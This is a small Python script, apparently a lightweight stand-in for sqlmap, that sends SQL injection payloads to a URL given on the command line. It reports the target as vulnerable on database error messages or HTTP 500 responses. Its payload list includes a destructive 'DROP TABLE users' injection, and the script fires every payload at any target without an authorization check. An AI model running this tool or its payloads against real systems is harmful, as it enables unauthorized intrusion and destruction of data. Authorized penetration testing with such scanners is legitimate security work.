import sys
import urllib.request
import urllib.error
import time

def main():
    if len(sys.argv) < 2:
        print("Usage: py tiny_sqlmap.py <target_url>")
        sys.exit(1)
        
    url = sys.argv[1]
    if not url.startswith('http'):
         url = 'http://' + url
         
    print(f"Starting ALISS Python SQLMap Fallback on {url}...")
    print("Testing common SQL injection payloads...\n")
    
    payloads = [
        "'",
        "' OR '1'='1",
        "\" OR \"1\"=\"1",
        "1; DROP TABLE users",
        "' UNION SELECT NULL--"
    ]
    
    vulnerable = False
    
    for payload in payloads:
        test_url = f"{url}?id={urllib.parse.quote(payload)}" if '?' not in url else f"{url}&test={urllib.parse.quote(payload)}"
        try:
            req = urllib.request.Request(test_url, headers={'User-Agent': 'ALISS-Security-Scanner/1.0'})
            response = urllib.request.urlopen(req, timeout=3)
            body = response.read().decode('utf-8', errors='ignore').lower()
            
            # Look for common SQL error messages
            errors = ["sql syntax", "mysql_fetch_array", "ora-01756", "postgresql query failed", "unclosed quotation mark"]
            if any(err in body for err in errors):
                print(f"[!] VULNERABILITY DETECTED with payload: {payload}")
                vulnerable = True
                
        except urllib.error.HTTPError as e:
            if e.code == 500:
                print(f"[!] Potential vulnerability (HTTP 500) with payload: {payload}")
                vulnerable = True
        except Exception as e:
            # Timeout or connection refused
            pass
            
        time.sleep(0.5) # Be gentle
        
    print("\nScan complete.")
    if vulnerable:
        print("=> Target appears to be VULNERABLE to SQL injection.")
    else:
        print("=> No obvious SQL injection vulnerabilities found with basic testing.")

if __name__ == "__main__":
    import urllib.parse
    main()
